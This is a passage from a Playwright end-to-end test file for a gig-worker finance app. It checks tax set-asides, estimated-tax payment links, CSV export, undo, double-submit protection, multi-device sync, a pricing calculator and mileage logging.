        assert f"tax year {yr}" in t and "Form 1040 - Income Tax" in t and "Estimated Tax" in t and "We never ask for those" in t and "48 hours" in t, t
        assert "California" not in t and "Your state" not in t, "Texas has no state income tax: no state step"
        assert await pg.input_value("#pnFed") == "360.00" and await pg.locator("#pnSt").count() == 0
        links = await pg.eval_on_selector_all("#pdpaynow a[href^='http']", "els => els.map(a => [a.getAttribute('href'), a.target, a.rel])")
        assert links == [["https://www.irs.gov/payments/pay-personal-taxes-from-your-bank-account", "_blank", "noopener noreferrer"]], links
        # and for someone in California: its own button too (#470: a comment had swallowed the address, so it opened "undefined")
        links = await pg.evaluate("""() => { const d = document.createElement('div'), t = {due: '2027-01-15', from: '2026-09-01', to: '2026-12-31'};
          d.innerHTML = payNowBox({log: [], paid: {}, est: {state: 'ca', status: 'single', se: 40000, y: 2026}}, {t, tax: 1000}); return [...d.querySelectorAll('a')].map(a => a.getAttribute('href')); }""")
        assert links == ["https://www.irs.gov/payments/pay-personal-taxes-from-your-bank-account", "https://www.ftb.ca.gov/pay/bank-account/index.asp"], links
        await pg.click("[data-pncopy='pnFed']"); await pg.wait_for_timeout(200)
        assert await pg.evaluate("navigator.clipboard.readText()") == "360.00", "Copy should put the plain amount on the clipboard"
        await pg.fill("#pnConf", "abc 123-XYZ<b>"); await pg.click("#pnConfSave"); await pg.wait_for_timeout(500)
        assert await pg.evaluate("window.__mockDB().client_data.some(r => (((r.data.settings || {}).payday || {}).conf || {})[taxDue().due] === 'abc123-XYZb')"), "the confirmation number is kept with its date, letters, digits and dashes only"
        assert "confirmation saved" in await pg.inner_text("#pdpaynow > summary")
        # where the money came from (#230 step 5): the year view and the CSV for a tax preparer
        t = await pg.inner_text("#pdyear")
        assert "No 1099?" in t and "report income from gig work" in t
        assert (await pg.get_attribute("#gigIncome a", "href")).startswith("https://www.irs.gov/")
        assert "Tips" in t and "$1,200.00" in t and "1 payment in" in t, t
        async with pg.expect_download() as dl: await pg.click("#pdcsv")
        csv = open(await (await dl.value).path()).read()
        assert csv.startswith('"Date","Amount","Work expenses","Where it came from"') and '"1200.00","0.00","Tips","no","360.00","120.00","180.00","540.00","0.00"' in csv, csv
        # a payment typed wrong (#247): Remove takes it out of the list and the totals, says the practice money already
        # added stays, keeps a line in the history, and Undo puts it back where it was
        log0 = "(window.__mockDB().client_data.map(r => ((r.data.settings || {}).payday || {}).log).find(l => l) || [])"
        before = await pg.evaluate(f"{log0}.length")
        await pg.click("[data-rm='0']"); await pg.wait_for_timeout(700)
        t = await pg.inner_text("#pdlist")
        assert "Removed the $1,200.00 payment" in t and "doesn't take back the $180.00" in t and "Take money out" in t, t
        assert await pg.evaluate(f"{log0}.length") == before - 1, "the removed payment should be gone from the saved list"
        assert "$0.00" in await pg.inner_text("#pdtax"), "its taxes should come off the Taxes card"
        assert await pg.evaluate("window.__mockDB().client_data.some(r => (r.data.history || []).some(h => h.what.includes('removed the $1,200.00 payment')))"), "the history keeps a record"
        assert await pg.evaluate("document.activeElement && document.activeElement.id") == "pdundo", "Undo gets the focus, so it's one tap (or Enter) away"
        await pg.click("#pdundo"); await pg.wait_for_timeout(700)
        assert await pg.evaluate(f"{log0}.length") == before and await pg.evaluate(f"{log0}[0].amt") == 1200, "Undo should put it back"
        assert "Removed the" not in await pg.inner_text("main") and "$360.00" in await pg.inner_text("#pdtax")
        # never twice (#245): a double tap saves one payment; a lost connection and a second try add one deposit; and two
        # real payments of the same size both count. Afterwards the extra ones are taken out again for the checks below.
        paid = "(() => { const S = window.__mockDB(), log = S.client_data.map(r => ((r.data.settings || {}).payday || {}).log).find(l => l && l.length); return {deposits: S.commands.filter(c => c.action === 'add_cash').length, splits: log.length, last: log[0]}; })()"
        tap2 = "(slow) => { window.__slow = slow; const b = document.querySelector('#pdf button[type=submit]'); b.click(); b.click(); return b.disabled; }"
        async def pay():
            await pg.fill("#pda", "1200"); await pg.fill("#pdt", "30"); await pg.fill("#pdc", "10"); await pg.fill("#pdi", "15")
        a = await pg.evaluate(paid)
        await pay(); off = await pg.evaluate(tap2, 300)
        assert off, "Save should be off while the payment is on its way (checked right after the taps: a save without a deposit is too fast to catch later)"
        await pg.wait_for_timeout(900); await pg.evaluate("window.__slow = 0"); c = await pg.evaluate(paid)
        assert (c["deposits"], c["splits"]) == (a["deposits"] + 1, a["splits"] + 1), f"a double tap should save one payment: {a} -> {c}"
        assert c["last"]["added"] and await pg.evaluate("id => window.__mockDB().commands.some(c => c.request_id === id)", c["last"]["id"]), "the payment and its deposit should share one ID number"
        await pay(); await pg.evaluate("window.__loseAnswer = 1"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(400)
        assert "won’t be saved twice" in await pg.evaluate("[...document.querySelectorAll('.toast')].pop().textContent"), "a lost connection should say it's safe to try again"
        assert await pg.locator(".toast").count() == 1
        await pg.wait_for_timeout(5300)
        assert await pg.locator(".toast [role=alert]").is_visible()
        await pg.click('.toast button[aria-label="Close message"]')
        assert await pg.locator(".toast").count() == 0
        assert (await pg.evaluate(paid))["splits"] == c["splits"] and await pg.input_value("#pda") == "1200", "nothing is written down until we know, and the form keeps what they typed"
        await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(700); d = await pg.evaluate(paid)
        assert (d["deposits"], d["splits"]) == (c["deposits"] + 1, c["splits"] + 1), f"trying again shouldn't deposit twice: {c} -> {d}"
        await pg.evaluate("window.__noRequestIds = true"); await pay(); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(700); e = await pg.evaluate(paid)
        await pg.evaluate("window.__noRequestIds = false")
        assert (e["deposits"], e["splits"]) == (d["deposits"] + 1, d["splits"] + 1), f"a second real payment of the same size should count, also before the database update has run: {d} -> {e}"
        # a payment with work expenses (#257) keeps them: in the saved split, its row, the year's total and the spreadsheet
        await pay(); await pg.fill("#pdcost", "300"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(900)
        w = await pg.evaluate("window.__mockDB().client_data.map(r => ((r.data.settings || {}).payday || {}).log).find(l => l && l.length)[0]")
        assert (w["amt"], w.get("cost"), w["tax"], w["cush"], w["inv"], w["spend"]) == (1200, 300, 270, 90, 135, 405), w
        assert "work expenses $300 · taxes $270" in await pg.inner_text("#pdlist")
        assert "with $300.00 in work expenses" in await pg.inner_text("#pdyear")
        async with pg.expect_download() as dl: await pg.click("#pdcsv")
        csv = open(await (await dl.value).path()).read()
        assert '"1200.00","300.00","Tips","no","270.00","90.00","135.00","405.00","0.00"' in csv, csv
        await pg.evaluate("""() => { const S = window.__mockDB(), p = S.client_data.map(r => (r.data.settings || {}).payday).find(p => p && p.log.length); p.log = p.log.slice(-1); localStorage.MOCKDB = JSON.stringify(S); }""")
        await pg.reload(); await pg.wait_for_timeout(1500)
        # work out the tax share: the page shows the parts and "Use this estimate" sets Taxes % and remembers it
        assert not await pg.evaluate("document.querySelector('#pdest').open"), "after the first split the estimate stays folded"
        await pg.click("#pdest > summary")
        assert await pg.is_disabled("#peuse"), "nothing to use until there's a profit"
        await pg.select_option("#pes", "single"); await pg.select_option("#pest", "none"); await pg.fill("#pese", "40000"); await pg.wait_for_timeout(100)
        want = await pg.evaluate("taxShare({status: 'single', state: 'none', se: 40000, w2: 0})")
        t = await pg.inner_text("#peout")
        assert f"About {want['pct']}%" in t and "Self-employment tax" in t and "None" in t and "Federal income tax" in t, t
        await pg.fill("#petp", "15000"); await pg.wait_for_timeout(100)
        t = await pg.inner_text("#peout")
        assert "About 15%" in t and "after $15,000 of tips came off" in t, "tips should lower the federal part (#286): " + t
        await pg.fill("#petp", ""); await pg.wait_for_timeout(100)
        await pg.fill("#pekids", "2"); await pg.wait_for_timeout(100)
        t = await pg.inner_text("#peout")
        assert "after the child tax credit" in t, "children should show in the federal part (#286): " + t
        await pg.fill("#pekids", ""); await pg.wait_for_timeout(100)
        await pg.select_option("#pest", "other"); await pg.wait_for_timeout(100)
        assert "Not included" in await pg.inner_text("#peout") and "isn't included" in await pg.inner_text("#peout"), "another state's tax should say it's not included"
        # another state (#286): until it's built in, people can add their state's share, on all of the profit
        assert await pg.is_visible("#pespBox")
        await pg.fill("#pesp", "5"); await pg.wait_for_timeout(100)
        t = await pg.inner_text("#peout")
        assert "5.0%" in t and "the 5% you entered" in t and "Not included" not in t, t
        assert await pg.evaluate("Math.abs(taxShare({status: 'single', state: 'other', se: 40000, statePct: 5, year: 2026}).dollars - taxShare({status: 'single', state: 'other', se: 40000, year: 2026}).dollars - 2000) < 0.01"), "5% of $40,000 is $2,000"
        await pg.fill("#pesp", ""); await pg.wait_for_timeout(100)
        await pg.select_option("#pest", "none"); await pg.wait_for_timeout(100)
        assert await pg.is_hidden("#pespBox"), "only for another state"
        await pg.select_option("#pest", "other"); await pg.wait_for_timeout(100)
        await pg.press("#pese", "Enter"); await pg.wait_for_timeout(600)
        assert await pg.input_value("#pdt") == str(want["pct"]), "using the estimate (Enter works too) should set Taxes %"
        assert await pg.evaluate("window.__mockDB().client_data.some(r => (((r.data.settings || {}).payday || {}).log || []).length === 1)"), "Enter in the estimate shouldn't save another split"
        assert await pg.evaluate(f"window.__mockDB().client_data.some(r => (((r.data.settings || {{}}).payday || {{}}).est || {{}}).pct === {want['pct']})"), "the estimate should be saved"
        assert f"about {want['pct']}%" in await pg.inner_text("#pdest > summary")
        await pg.click('[name="pdw"][value="yes"]'); assert await pg.input_value("#pdt") == "0", "a paycheck with tax taken out shouldn't set aside more"
        assert await pg.evaluate("document.querySelector('#pdest').hidden"), "no estimate needed when taxes were taken out"
        await pg.click('[name="pdw"][value="no"]'); assert await pg.input_value("#pdt") == str(want["pct"]), "the estimate is the new default for untaxed pay"
        await pg.click('[name="pdw"][value="yes"]')
        await pg.fill("#pdg", "12000"); await pg.click("#pdgs"); await pg.wait_for_timeout(500)
        assert "of your $12,000 goal" in await pg.inner_text("main")
        # the no-penalty target on the page: last year's $8,000 federal tax minus $2,000 taken out of job pay is $1,500 by
        # each date; $360 is set aside for this one, so it's $1,140 short (the estimate above picked "another state")
        assert "Avoid an underpayment penalty" in await pg.inner_text("#pdsafe > summary")
        await pg.click("#pdsafe > summary"); await pg.fill("#sff", "8000"); await pg.fill("#sfw", "2000"); await pg.click("#sfsave"); await pg.wait_for_timeout(600)
        t = await pg.inner_text("#pdtax")
        assert "No-penalty target" in t and "$1,500" in t and "Short $1,140" in t and "California" not in t.split("No-penalty target")[1].split("Change last year")[0], t
        assert await pg.evaluate("window.__mockDB().client_data.some(r => (((r.data.settings || {}).payday || {}).safe || {}).fed === 8000)"), "the target should be saved"
        # steady paycheck (#230 step 3): $91,000 a month of essentials makes any day of the month lean. A $1,000 payment then
        # skips investing, offers the $120 in the cushion, records taking it, and keeps the 15% investing default
        await pg.click("#pdess > summary"); await pg.fill("#pde-rent", "90000"); await pg.fill("#pde-food", "1000")
        assert "$91,000" in await pg.inner_text("#pdesst")
        await pg.click("#pdesss"); await pg.wait_for_timeout(600)
        assert "Steady paycheck: $91,000 a month" in await pg.inner_text("#pdess > summary")
        assert "$182,000" in await pg.inner_text("main"), "two months of essentials should be shown"
        await pg.fill("#pda", "1000"); await pg.wait_for_timeout(150)
        assert await pg.input_value("#pdi") == "0", "a lean month should skip investing for this payment"
        assert await pg.locator(".pdReview dd").nth(2).inner_text() == "$0.00"
        t = await pg.inner_text("#pdlean")
        assert "Lean month so far" in t and "Take $120 from my cushion" in t and "Investing is set to 0%" in t, t
        await pg.check("#pdtake"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(900)
        assert await pg.evaluate("window.__mockDB().client_data.some(r => { const p = (r.data.settings || {}).payday || {}; return p.log && p.log[0].out === 120 && p.log[0].lean === true && p.pct.inv === 15; })"), "taking from the cushion should be saved, and the investing default kept"
        assert "Saved so far: $100.00" in await pg.inner_text("main"), "the cushion should show $120 + $100 - $120"
        await pg.fill("#pda", "1000"); await pg.wait_for_timeout(150); assert "You also took $120 from your cushion this month" in await pg.inner_text("#pdlean"), "a second payment should count what was already taken"
        await pg.fill("#pda", ""); await pg.wait_for_timeout(100)
        await pg.screenshot(path=os.path.join(HERE, "phone_payday.png"), full_page=True)
        await pg.click("#pdpaid"); await pg.wait_for_timeout(500)
        assert "$0.00" in await pg.inner_text("#pdtax"), "marking it paid should clear the amount for that date"
        assert "You marked this one paid" in await pg.inner_text("#pdtax"), "the no-penalty target should follow 'I've paid this one'"
        # after "I've paid this one" (#246): a payment split later still counts toward that date, "I've paid this too"
        # covers it, and a mistaken tap can be undone
        t = await pg.inner_text("#pdtax")
        assert "marked it paid on" in t and "Set aside since you paid: $0.00" in t, t
        await pg.fill("#pda", "500"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(900)
        late = await pg.evaluate("window.__mockDB().client_data.map(r => ((r.data.settings || {}).payday || {}).log).find(l => l && l.length)[0].tax")
        t = await pg.inner_text("#pdtax")
        assert late > 0 and f"Set aside since you paid: ${late:,.2f}" in t and "I've paid this too" in t, t
        await pg.click("#pdunpaid"); await pg.wait_for_timeout(500)
        t = await pg.inner_text("#pdtax")
        assert "marked it paid" not in t and "I've paid this one" in t, "Undo should take back a mistaken tap: " + t
        await pg.click("#pdpaid"); await pg.wait_for_timeout(500)
        assert "Set aside since you paid: $0.00" in await pg.inner_text("#pdtax")
        sums = await pg.evaluate("""() => { const pd = {log: [{d: '2026-12-28', tax: 300}, {d: '2026-11-03', tax: 360}], paid: {'2027-01-15': '2026-12-20'}, paidAmt: {'2027-01-15': 360}};
            const old = {log: pd.log, paid: pd.paid}; return [paySums(pd, '2026-12-29').tax, paySums(pd, '2026-12-29').total, paySums(old, '2026-12-29').tax]; }""")
        assert sums == [300, 660, 0], f"$300 set aside after paying counts; a date marked paid before amounts were kept stays paid: {sums}"
        # from January 1 to 15 new pay already belongs to the April date (#246): the card shows both (same in Apr, Jun, Sep)
        jan = await pg.evaluate("""() => { const pd = {log: [{d: '2027-01-05', tax: 400}, {d: '2026-11-03', tax: 360}], paid: {}}, s = paySums(pd, '2027-01-05');
            return {due: s.t.due, tax: s.tax, next: s.next && s.next.t.due, nextTax: s.next && s.next.tax, html: taxCard(pd, s, false),
                    dec: paySums(pd, '2026-12-20').next, jun: paySums(pd, '2027-06-03').next.t.due, empty: taxCard({log: []}, paySums({log: []}, '2027-01-05'), false)}; }""")
        assert (jan["due"], jan["tax"], jan["next"], jan["nextTax"], jan["dec"], jan["jun"]) == ("2027-01-15", 360, "2027-04-15", 400, None, "2027-09-15"), jan
        assert "Already set aside for the payment due <b>Apr 15, 2027</b>" in jan["html"] and "$400.00" in jan["html"], jan["html"][:700]
        assert "counts toward the payment due <b>Apr 15, 2027</b>" in jan["empty"], "with nothing set aside yet, say where new pay goes"
        # past due dates (#230 step 6): a payment from 200 days ago belongs to a due date that has passed
        await pg.evaluate("""() => { const S = window.__mockDB(), r = S.client_data.find(r => ((r.data.settings || {}).payday || {}).log);
          const d = new Date(Date.now() - 200 * 864e5), iso = d.getFullYear() + "-" + String(d.getMonth() + 1).padStart(2, "0") + "-" + String(d.getDate()).padStart(2, "0");
          r.data.settings.payday.log.push({d: iso, amt: 1000, tax: 300, cush: 0, inv: 0, spend: 700, src: "app"}); localStorage.setItem('MOCKDB', JSON.stringify(S)); }""")
        await pg.reload(); await pg.wait_for_timeout(1500)
        t = await pg.inner_text(".pdpast")
        assert "Past due dates" in t and "Set aside $300.00" in t and "not marked paid" in t, t
        await pg.fill("input[id^='pp-']", "250"); await pg.click("[data-paid]"); await pg.wait_for_timeout(600)
        t = await pg.inner_text(".pdpast")
        assert "paid $250.00" in t and "$50.00 left over" in t, t
        await pg.click("[data-unpaid]"); await pg.wait_for_timeout(600)
        assert "not marked paid" in await pg.inner_text(".pdpast"), "a past date marked paid by mistake can be undone (#246)"
        # two devices and quick closes (#268). The record is written whole, so a page left open used to write its old copy
        # over a payment logged on another device, and a change made just before closing the app was never sent.
        rec = "window.__mockDB().client_data.find(r => ((r.data.settings || {}).payday || {}).log)"
        other = """(p) => { const S = window.__mockDB(), r = S.client_data.find(r => ((r.data.settings || {}).payday || {}).log);
            r.data.settings.payday.log.unshift({id: p.id, d: p.d, amt: p.amt, tax: 0, cush: 0, inv: 0, spend: p.amt, added: false});
            r.updated_at = new Date(Date.now() + 1000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }"""
        hide = "() => { Object.defineProperty(document, 'hidden', {value: true, configurable: true}); document.dispatchEvent(new Event('visibilitychange')); }"
        show = "() => { delete document.hidden; document.dispatchEvent(new Event('visibilitychange')); }"
        day = await pg.evaluate("(() => { const t = new Date(); return t.getFullYear() + '-' + String(t.getMonth() + 1).padStart(2, '0') + '-' + String(t.getDate()).padStart(2, '0'); })()")
        amts = f"{rec}.data.settings.payday.log.map(e => e.amt)"
        ess = await pg.evaluate(f"{rec}.data.settings.payday.ess")
        await pg.evaluate(other, {"id": "phone-1", "d": day, "amt": 777})          # a phone logs a payment; this page doesn't know
        await pg.click("#pdess > summary"); await pg.fill("#pde-rent", "2000"); await pg.click("#pdesss"); await pg.wait_for_timeout(900)
        assert 777 in await pg.evaluate(amts), "a payment saved on another device shouldn't be written over by this page's next save"
        assert await pg.evaluate(f"{rec}.data.settings.payday.ess.rent") == 2000, "this page's own change is saved on top"
        assert "$777.00" in await pg.inner_text("main"), "the other device's payment should show here once it came in"
        await pg.evaluate(other, {"id": "phone-2", "d": day, "amt": 555})          # coming back to the app picks up a new one
        await pg.evaluate(hide); await pg.evaluate(show); await pg.wait_for_timeout(500)
        assert "$555.00" in await pg.inner_text("main"), "coming back to the app should show what another device saved"
        await pg.click("#pdess > summary"); await pg.fill("#pde-rent", "2100"); await pg.click("#pdesss")
        await pg.evaluate(hide); await pg.wait_for_timeout(120)                     # closed right away: well before the usual 0.4 s
        assert await pg.evaluate(f"{rec}.data.settings.payday.ess.rent") == 2100, "a change made just before the app is hidden should be sent at once"
        await pg.evaluate(show)
        await pg.evaluate("window.__failData = 99")                                 # the connection drops
        await pg.fill("#pda", "321"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(600)
        t = await pg.evaluate("[...document.querySelectorAll('.toast')].pop().textContent")
        assert "isn’t saved yet" in t and not t.startswith("Saved"), "a payment should say Saved only once the database has it: " + t
        assert 321 not in await pg.evaluate(amts)
        await pg.evaluate("window.__failData = 0; dispatchEvent(new Event('online'))"); await pg.wait_for_timeout(600)
        assert 321 in await pg.evaluate(amts), "it should be saved when the connection is back"
        assert "saved now" in await pg.evaluate("[...document.querySelectorAll('.toast')].pop().textContent")
        m = await pg.evaluate("""() => mergeData(
            {s: {a: 1, b: 1, c: 1}, log: [{id: 1, amt: 5}, {id: 2, amt: 6}], history: [{at: '2026-12-01T10:00', what: 'old'}]},
            {s: {a: 2, b: 1, c: 2}, log: [{id: 3, amt: 7}, {id: 1, amt: 5}], history: [{at: '2026-12-03T10:00', what: 'mine'}, {at: '2026-12-01T10:00', what: 'old'}]},
            {s: {a: 1, b: 3, c: 3}, log: [{id: 4, amt: 8}, {id: 1, amt: 9}, {id: 2, amt: 6}], history: [{at: '2026-12-02T10:00', what: 'theirs'}, {at: '2026-12-01T10:00', what: 'old'}]})""")
        assert m["s"] == {"a": 2, "b": 3, "c": 2}, f"each device's setting is kept, and the newer save wins a tie: {m['s']}"
        assert [(e["id"], e["amt"]) for e in m["log"]] == [(3, 7), (4, 8), (1, 9)], f"both new payments kept, the removed one stays gone: {m['log']}"
        assert [h["what"] for h in m["history"]] == ["mine", "theirs", "old"]
        await pg.evaluate(f"(ess) => {{ const S = window.__mockDB(), r = {rec}; r.data.settings.payday.log = r.data.settings.payday.log.filter(e => ![777, 555, 321].includes(e.amt));"
                          " r.data.settings.payday.ess = ess; r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }", ess)
        await pg.reload(); await pg.wait_for_timeout(1200)
        await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        assert "Plan your next payment" in await pg.inner_text("main"), "Home should show the Payday Split card once it's been used"
        # "What should I charge?" (#273): Payday Split's math backwards. The issue's example both ways round (keep $300, $80 of
        # supplies, 25%: charge $480), no costs, 0% and 60% tax (at 60%, $829.99 already leaves $300.00 once the tax rounds
        # to the cent), a 10% app fee, a price that doesn't cover costs, and every price is the smallest one, to the cent,
        # that leaves what you wanted
        ch = await pg.evaluate("""() => { const P = (k, c, f, t) => chargePrice(k, c, f, t), S = (p, c, f, t) => chargeSplit(p, c, f, t), bad = [];
          for (const [k, c, f, t] of [[300, 80, 0, 25], [300, 0, 0, 25], [300, 80, 0, 0], [300, 80, 0, 60], [300, 80, 10, 25], [123.45, 17.3, 3, 27], [0.5, 0, 0, 30]]) {
            const r = P(k, c, f, t), less = S(r.price - 0.01, c, f, t);
            if (r.keep < k - 1e-9 || less.keep >= k - 1e-9) bad.push(`${k}/${c}/${f}/${t}: ${r.price} keeps ${r.keep}, a cent less keeps ${less.keep}`); }
          return {bad, ex: P(300, 80, 0, 25), back: S(480, 80, 0, 25), zero: P(300, 0, 0, 25).price, t0: P(300, 80, 0, 0).price, t60: P(300, 80, 0, 60), fee: P(300, 80, 10, 25), short: S(50, 80, 0, 25).keep}; }""")
        assert ch["bad"] == [], ch["bad"]
        assert (ch["ex"]["price"], ch["ex"]["tax"], ch["ex"]["keep"]) == (480, 100, 300) and (ch["back"]["tax"], ch["back"]["keep"]) == (100, 300), ch
        assert (ch["zero"], ch["t0"], ch["t60"]["price"], ch["t60"]["tax"]) == (400, 380, 829.99, 449.99) and (ch["fee"]["price"], ch["fee"]["fee"], ch["fee"]["keep"]) == (533.33, 53.33, 300) and ch["short"] < 0, ch
        await pg.goto(B+"#charge"); await pg.wait_for_timeout(600)
        await pg.fill("#chKeep", "300"); await pg.fill("#chCost", "80"); await pg.fill("#chTax", "25"); await pg.fill("#chHours", "4"); await pg.wait_for_timeout(150)
        t = await pg.inner_text("#chOut")
        assert "Charge $480.00" in t and "$100.00" in t and "$300.00" in t and "$75.00" in t, t
        await pg.click("[data-chway='offer']"); await pg.fill("#chOffer", "50"); await pg.wait_for_timeout(150)
        assert "doesn't cover the work expenses" in await pg.inner_text("#chOut")
        await pg.fill("#chOffer", "480"); await pg.wait_for_timeout(150)
        assert "You'd keep $300.00" in await pg.inner_text("#chOut")
        await pg.fill("#chName", "Garage <b>cleanout</b>"); await pg.click("#chSave"); await pg.wait_for_timeout(200); await pg.click("#chSave"); await pg.wait_for_timeout(500)
        assert await pg.evaluate(f"{rec}.data.settings.payday.jobs.length") == 1, "a double tap saves one job"
        job = await pg.evaluate(f"{rec}.data.settings.payday.jobs[0]")
        assert (job["name"], job["price"], job["got"], job["cost"], job["keep"]) == ("Garage <b>cleanout</b>", 480, 480, 80, 300), job
        assert "Garage <b>cleanout</b>" in await pg.inner_text("#chJobs"), "a job name is shown as typed, never as page code"
        await pg.click("[data-chpaid='0']"); await pg.wait_for_timeout(900)
        assert (await pg.input_value("#pda"), await pg.input_value("#pdcost")) == ("480.00", "80.00"), "Got paid should open Payday Split filled in"
        assert await pg.evaluate("document.activeElement.matches('#pdf button[type=submit]')"), "Save is next"
        putback = f"(p) => {{ const S = window.__mockDB(), r = {rec}; r.data.settings = JSON.parse(p); r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}"
        keepC = await pg.evaluate(f"JSON.stringify({rec}.data.settings)"); usualT = json.loads(keepC)["payday"]["pct"]["tax"]
        assert await pg.input_value("#pdt") == "25" and usualT != 25, "Got paid should keep the tax share the job was priced with"
        await pg.evaluate("() => { const a = document.querySelector('#pdadd'); if (a) a.checked = false; }"); await pg.click('#pdf button[type="submit"]'); await pg.wait_for_timeout(900)
        p = await pg.evaluate(f"{rec}.data.settings.payday"); assert (p["log"][0]["tax"], p["pct"]["tax"]) == (100, usualT), f"one job's tax share isn't the new usual share: {p['log'][0]} {p['pct']}"
        await pg.evaluate(putback, keepC); await pg.reload(); await pg.wait_for_timeout(1200)
        # "Miles and costs" (#471). The math first: the 2026 rate changed on July 1, a year counts miles or car costs and never
        # both, meals count half, a split's work expenses are added in, a paycheck's never, and the tax saved is the tax with
        # and without them. A 2027 drive uses the newest rate until the IRS's is added.
        wk = await pg.evaluate("""() => { const pd = {miles: [{id: 'a', d: '2026-06-30', mi: 100, why: 'x'}, {id: 'b', d: '2026-07-01', mi: 100, why: 'y'}, {id: 'c', d: '2025-12-31', mi: 100, why: 'z'}],
            costs: [{id: 'd', d: '2026-03-01', amt: 60, cat: 'car'}, {id: 'e', d: '2026-03-01', amt: 41, cat: 'meals'}, {id: 'f', d: '2026-03-02', amt: 10.1, cat: 'park'}, {id: 'g', d: '2026-03-02', amt: 5, cat: 'nope'}],
            log: [{d: '2026-04-01', amt: 1000, cost: 80}, {d: '2026-04-02', amt: 1000, cost: 999, w: true}]};
          const m = workYear(pd, '2026'), c = workYear(Object.assign({}, pd, {carWay: {2026: 'car'}}), '2026'), est = {se: 30000, status: 'single', state: 'none'};
          const T = se => taxShare({status: 'single', state: 'none', se, year: 2026}).dollars, sv = workSaved({est, log: []}, '2026', 1000), tipT = se => taxShare({status: 'single', state: 'none', se, tips: 20000, year: 2026}).dollars;
          return {tips: Math.abs(workSaved({est: Object.assign({tips: 20000}, est), log: []}, '2026', 1000).amt - (tipT(31000) - tipT(30000))) < 1e-6 && tipT(31000) - tipT(30000) < T(31000) - T(30000) - 1, rates: ['2024-05-01', '2025-05-01', '2026-06-30', '2026-07-01', '2027-02-01', '2023-12-31'].map(mileRate), miles: m.miles, total: m.total, way: m.way, car: c.total, last: workYear(pd, '2025').total,
            saved: Math.abs(sv.amt - (T(31000) - T(30000))) < 1e-6 && sv.amt > 141, none: workSaved({log: []}, '2026', 100), zero: workSaved({est}, '2026', 0),
            paid: workSaved({log: [{d: '2026-02-01', amt: 20000}]}, '2026', 1000).amt > 141, csv: workCsv(pd, '2026')}; }""")
        assert wk["rates"] == [.67, .70, .725, .76, .76, 0], wk["rates"]
        assert (wk["miles"], wk["way"], wk["last"]) == (148.5, "miles", 70), wk
        assert wk["total"] == round(148.5 + 20.5 + 10.1 + 5 + 80, 2) and wk["car"] == round(60 + 20.5 + 10.1 + 5 + 80, 2), wk
        assert wk["tips"], "the tips in the tax estimate should count in the tax the costs save"
        assert wk["saved"] and wk["paid"] and wk["none"] is None and wk["zero"] is None, wk
        assert '"2026-06-30","Drive","x","9","100","0.725","72.50","yes"' in wk["csv"] and '"Gas, repairs and other car costs","","9","","","60.00","no"' in wk["csv"] and '"41.00","half"' in wk["csv"] and '"Total","","264.10",""' in wk["csv"], wk["csv"]
        # then the page: a drive counted both ways, a double tap saves one, what's missing is asked for, words are shown as
        # typed, one tap repeats a usual drive, only one of miles and gas counts, Remove and Undo, the file, and the question
        keepW = await pg.evaluate(f"JSON.stringify({rec}.data.settings)")
        wset = f"{rec}.data.settings.payday"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(500); await pg.click('.payday [href="#miles"]'); await pg.wait_for_timeout(600)
        assert "Nothing logged" in await pg.inner_text("#mcYear") or "off your taxable profit" in await pg.inner_text("#mcYear")
        await pg.fill("#mcMi", "18"); await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(200)
        assert "Add where you went" in await pg.inner_text(".toast") and not await pg.evaluate(f"({wset}.miles || []).length")
        # what's wrong is tied to its box until they type; more than 3,000 miles or $1,000,000 is asked about, never cut
        fld = "(() => { const e = document.activeElement, d = e.getAttribute('aria-describedby'); return [e.id, e.getAttribute('aria-invalid'), d ? document.getElementById(d).textContent : null]; })()"
        assert await pg.evaluate(fld) == ["mcWhy", "true", "Add where you went and what for. The IRS asks for it."], await pg.evaluate(fld)
        await pg.fill("#mcWhy", "x"); assert await pg.evaluate(fld) == ["mcWhy", None, None] and await pg.locator("#mcErr").count() == 0, "typing clears it"
        await pg.fill("#mcMi", "8200"); assert not await pg.inner_text("#mcNow"); await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(300)
        assert await pg.evaluate(fld) == ["mcMi", "true", "Enter up to 3,000 miles at a time."] and not await pg.evaluate(f"({wset}.miles || []).length"), "8,200 miles must not be saved as 3,000"
        await pg.click('[data-mc="cost"]'); await pg.fill("#mcAmt", "2000000"); await pg.select_option("#mcCat", "tools"); await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(300)
        assert await pg.evaluate(fld) == ["mcAmt", "true", "Enter up to $1,000,000 at a time."] and not await pg.evaluate(f"({wset}.costs || []).length")
        await pg.fill("#mcAmt", ""); await pg.select_option("#mcCat", ""); await pg.click('[data-mc="drive"]'); await pg.fill("#mcMi", "18")
        await pg.check("#mcRound"); await pg.fill("#mcWhy", "Long Beach <b>Lopez</b> job"); rate = await pg.evaluate("mileRate(document.querySelector('#mcD').value)")
        assert "36 miles" in await pg.inner_text("#mcNow") and f"${36 * rate:.2f}" in await pg.inner_text("#mcNow")
        await pg.evaluate("() => { const b = document.querySelector('#mcf button[type=submit]'); b.click(); b.click(); }"); await pg.wait_for_timeout(900)
        got = await pg.evaluate(f"{wset}.miles")
        assert len(got) == 1 and got[0]["mi"] == 36 and got[0]["why"] == "Long Beach <b>Lopez</b> job" and got[0]["id"], got
        assert "Long Beach <b>Lopez</b> job" in await pg.inner_text("#mcList"), "shown as typed, never as page code"
        await pg.click("[data-mcu='0']"); assert (await pg.input_value("#mcMi"), await pg.is_checked("#mcRound")) == ("36", False), "a usual drive fills in as it was counted"
        await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(900)
        await pg.click('[data-mc="cost"]'); await pg.fill("#mcAmt", "40"); await pg.click('#mcf button[type="submit"]'); await pg.wait_for_timeout(200)
        assert "Choose what kind" in await pg.inner_text(".toast")
